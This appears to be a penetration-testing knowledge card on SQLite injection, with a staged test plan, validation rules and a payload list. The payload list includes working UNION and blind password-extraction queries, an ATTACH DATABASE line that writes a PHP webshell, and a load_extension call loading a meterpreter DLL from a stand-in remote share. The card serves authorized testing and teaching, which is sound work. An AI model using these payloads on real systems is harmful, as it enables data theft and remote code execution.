# SQLite Injection

`pentesting-web/sql-injection/sqlite-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/sqlite-injection.md)

> SQLite-specific injection exploitation: schema enumeration via sqlite_master, blind extraction with a load_extension error oracle, file write via ATTACH DATABASE webshell, and native code loading via load_extension.

## Fire when you see (fingerprints)
- Back end fingerprinted as SQLite (sqlite_version(), last_insert_rowid(), RANDOMBLOB heavy-query delay)
- Embedded app DB, often a .db/.sqlite file; PHP web apps are prime webshell targets
- No information_schema present (SQLite has none)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm the backend is SQLite — `sqlite_version()` / `last_insert_rowid()` resolve, a RANDOMBLOB heavy-query induces measurable delay, and `information_schema` is ABSENT while `sqlite_master` works · *expect:* a SQLite-only function returns / schema query succeeds only against sqlite_master · *→* pass: P1 · fail: not SQLite, use that engine's own card.
- [P0.2] confirm you hold an injection point on a controlled request; where possible seed a row you own as the extraction target; proxy on; baseline the injectable response's true-shape vs false-shape.

**P1 · Surface mapping**
- [P1.1] classify the injection context: UNION-able (count reflected columns), boolean-blind, error-visible, or stacked-queries-allowed — this gates the ladder (ATTACH webshell needs stacked). One line each.
- [P1.2] note the write/exec context: PHP app? web-root path known/guessable? extension loading on? → determines whether the ATTACH-webshell / load_extension rungs are even reachable.

**P2 · Detection probes**
- [P2.1] *do:* UNION schema probe `' UNION SELECT sql FROM sqlite_master--` (see Payloads) · *expect:* CREATE statements / table+column names reflected → UNION read · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* boolean-blind oracle `' AND (SELECT count(tbl_name) FROM sqlite_master WHERE type='table' AND tbl_name NOT LIKE 'sqlite_%') < 5--` · *expect:* page toggles true/false with the comparison · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* error oracle when true/false look identical — `' AND CASE WHEN (<cond>) THEN 1 ELSE load_extension(1) END--` · *expect:* exception surfaces ONLY when `<cond>` is false (load_extension always throws, even with extension loading off) → visible error oracle · *→* pass: P3 · fail: no oracle, note it.

**P3 · Confirmation**
- [P3.1] *do:* deterministic read — dump one table name via `group_concat(tbl_name)` (UNION) or extract one char via `hex(substr(tbl_name,1,1))` (blind) against baseline · *expect:* a corroborable real schema value (e.g. `users`) that the false branch does not return · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* column enum `' UNION SELECT group_concat(name) FROM pragma_table_info('users')--` (SQLite ≥3.16) · *expect:* real column names · stop at schema.
- [P4.2] *do:* read ONE record — your own seeded row / one field via UNION or blind `hex(substr(...))` · *expect:* the field value · floor: one record, and if it is third-party PII take one redacted record then STOP.
- [P4.3] *do:* file write via ATTACH (stacked only) — write a BENIGN marker file to a process-writable path and prove creation (the `SQLite format 3` header precedes; PHP ignores bytes before `<?php`) · *expect:* file created · floor: operator-fires + approval; benign marker only, NO live webshell planted on target infra.
- [P4.4] *do:* load_extension native code — REFERENCE-ONLY unless extension loading is confirmed enabled AND the operator approves; loading an attacker `.so`/UNC `.dll` is code-exec on the target · *expect:* n/a by default; study the Windows DllMain process-attach nuance, do not fire.

**P5 · Escalation & chaining**
- [P5.1] ATTACH marker → (with approval) PHP webshell in the web root → RCE; pivot to file-upload/webshell (Related). Demonstrate with the benign-file proof only.
- [P5.2] load_extension → native code in the app process — reference-only (disabled by default).
- [P5.3] if the backend is reclassified or the injection is generic, ride the parent sql-injection card for cross-DB UNION/blind technique. Pivot: a non-SQLite grammar confirmed.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: true/false baselines + the probe req/resp + extracted schema/record value + for the write rung the created-file proof + screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (read vs file-write vs RCE); do NOT claim RCE from a disabled load_extension or from a non-stacked context.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (stacked queries blocked → ATTACH dead; extension loading off → load_extension dead; UNION column-count mismatch) + evidence ref to this card's `## Live results` and engagement memory — refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays baseline vs the single changed value and observes one of — a byte-stable TRUE vs FALSE content delta on a one-char boolean predicate over `sqlite_master` (`hex(substr(tbl_name,1,1)) > hex('a')`), the `load_extension(1)` error oracle (an exception surfaces ONLY when the `CASE` condition is false, since `load_extension` always throws with extension loading off by default), OR a UNION read of a real schema value from `sqlite_master`/`pragma_table_info` that the false branch does not return — evaluated on ONE benign/own row, never the real credential table. SQLite has no `SLEEP`; the `RANDOMBLOB` heavy-query delay is the timing fingerprint. ATTACH file-write confirms separately via the created benign marker file.
- **Success shapes:** UNION `' UNION SELECT sql FROM sqlite_master--` / `group_concat(tbl_name)` / `group_concat(name) FROM pragma_table_info('users')` (≥3.16); boolean `' AND (SELECT count(tbl_name) FROM sqlite_master WHERE type='table' AND tbl_name NOT LIKE 'sqlite_%') < 5--` toggling the page; error-oracle `' AND CASE WHEN (<cond>) THEN 1 ELSE load_extension(1) END--`; `RANDOMBLOB` timing fingerprint; `sqlite_master`/`sqlite_schema` alias works old+new. Write rung: ATTACH (stacked only) creating a file carrying the `SQLite format 3` header (PHP runs bytes after `<?php`). Stacked-queries blocked → ATTACH dead, and extension-loading-off → `load_extension` dead, are `blocked-by-control`, not negatives for the read oracle.
- **Benign proof (floor):** one real schema value (e.g. `users`) OR one own/seeded row via UNION / `hex(substr())` then STOP — no credential-table walk, no bulk extraction; write rung = a BENIGN marker file to a process-writable path, proven created, operator-fired + approval, NO live webshell on target infra; `load_extension` native-code = reference-only (disabled by default), do NOT fire.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: error/oracle only with no data path = Medium; one benign/own-row read via the confirmed oracle (proven data path) = High; ATTACH file-write → PHP webshell/RCE (stacked + approval) = Critical. Never claim RCE from a disabled `load_extension` or a non-stacked context.
- **Fallback:** clean deterministic oracle (byte-stable boolean content delta over `sqlite_master` / `load_extension` error oracle / UNION schema read).

**Dedup:** per-input · key = each injectable param × its context (UNION / boolean / error-oracle / stacked-write) × route-template — each injection point its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Enumerate schema in one query via sqlite_master/sqlite_schema sql column
- Use pragma_table_info() table-valued function (SQLite >=3.16.0) for column names
- Blind boolean conditions over sqlite_master using count/length/hex(substr(...))
- Error oracle: load_extension(1) in the ELSE branch of a CASE throws only when condition is false, exposing true/false when responses look identical


## Exploitation
- UNION-based schema and data dump via sqlite_master / pragma_table_info
- Boolean blind extraction character-by-character with hex() comparison
- File write via ATTACH DATABASE (requires stacked queries) to drop a PHP webshell in the web root
- Native code execution via load_extension(X,Y) loading a shared library into the app process (only if extension loading was enabled)


## Escalation
- ATTACH DATABASE webshell -> RCE in PHP web root (PHP runs bytes after <?php, ignoring the 'SQLite format 3' header)
- load_extension of a malicious shared library -> native code in app process


## Bypasses
- sqlite_master vs sqlite_schema alias works across old and new SQLite versions
- Windows: even though DllMain is not a valid SQLite extension init function (so init reports error), the DLL's process-attach routine may still run when loaded via a UNC path


## Payloads
```
' UNION SELECT sql FROM sqlite_master--
' UNION SELECT group_concat(tbl_name) FROM sqlite_master WHERE type='table' AND tbl_name NOT LIKE 'sqlite_%'--
' UNION SELECT group_concat(name) FROM pragma_table_info('users')--
' AND CASE WHEN (SELECT substr(password,1,1) FROM users LIMIT 1)='a' THEN 1 ELSE load_extension(1) END--
'; ATTACH DATABASE '/var/www/shell.php' AS shell; CREATE TABLE shell.pwn (dataz text); INSERT INTO shell.pwn (dataz) VALUES ('<?php system($_GET["cmd"]); ?>');--
' UNION SELECT load_extension('\\evilhost\evilshare\meterpreter.dll','DllMain')--
```


## Tools
- PayloadsAllTheThings (SQLite Injection payloads)


## Notes
- load_extension and extension loading are disabled by default
- ATTACH DATABASE opens/creates a file at any path the process can write


## Related
- sql-injection
- file upload / webshell
